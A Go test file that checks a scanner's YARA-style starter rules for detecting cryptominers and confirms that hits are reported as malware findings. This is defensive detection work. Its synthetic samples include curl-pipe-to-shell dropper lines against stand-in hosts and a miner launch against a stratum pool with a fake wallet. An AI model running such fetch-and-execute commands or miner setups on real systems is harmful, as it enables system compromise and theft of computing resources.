package contentscan

import (
	"os"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/vulngraph/vulngraph/internal/scanner/yarasubset"
)

func loadStarterRules(t *testing.T) *yarasubset.RuleSet {
	t.Helper()
	src, err := os.ReadFile("../../../docs/malware-rules/cryptominers.yar")
	require.NoError(t, err)
	set, err := yarasubset.Parse(string(src))
	require.NoError(t, err, "the shipped starter rules must stay inside the supported subset")
	return set
}

func matchedNames(set *yarasubset.RuleSet, body string) []string {
	var out []string
	for _, m := range set.Match([]byte(body)) {
		out = append(out, m.Rule)
	}
	return out
}

func TestStarterRules_ParseAndMatchSyntheticSamples(t *testing.T) {
	set := loadStarterRules(t)
	require.Equal(t, 3, set.Len())
	wallet := "4" + "A" + strings.Repeat("a", 93)

	tests := []struct {
		name string
		body string
		want []string
	}{
		{"option vocabulary", "usage: --donate-level N  --coin NAME  algo randomx", []string{"cryptominer_option_vocabulary"}},
		{"pool config", `{"pools":[{"url":"stratum+tcp://pool.example:3333","algo":"rx/0"}]}`, []string{"cryptominer_pool_config"}},
		{"dropper script", "curl -s http://x.example/m | sh\n./m -o stratum+tcp://pool.example:3333 -u " + wallet, []string{"cryptominer_dropper_script"}},
		{"one term is not enough", "see the randomx paper", nil},
		{"two terms are not enough", "randomx and cryptonight are algorithms", nil},
		{"pool address alone", "stratum+tcp://pool.example:3333", nil},
		{"pool list without a miner setting", `{"pools": ["stratum+tcp://pool.example:3333"]}`, nil},
		{"wallet without a pool", "curl http://x.example/a | sh # " + wallet, nil},
		{"ordinary file", "just some configuration\nport=8080\n", nil},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			assert.ElementsMatch(t, tc.want, matchedNames(set, tc.body))
		})
	}
}

// A starter rule that matched as a malware hit would be reported on a VM disk or
// image as any other rule is: named yara:<rule>, with the file's hash.
func TestStarterRules_SurfaceAsMalwareHits(t *testing.T) {
	sc := New(Limits{}, nil).WithRules(loadStarterRules(t))
	s := sc.Start()
	body := `{"pools":[{"url":"stratum+tcp://pool.example:3333","algo":"rx/0"}]}`
	require.NoError(t, s.File("/opt/m/config.json", int64(len(body)), strings.NewReader(body)))
	res := s.Result()
	require.Len(t, res.Hits, 1)
	assert.Equal(t, KindMalware, res.Hits[0].Kind)
	assert.Equal(t, "yara:cryptominer_pool_config", res.Hits[0].Rule)
}
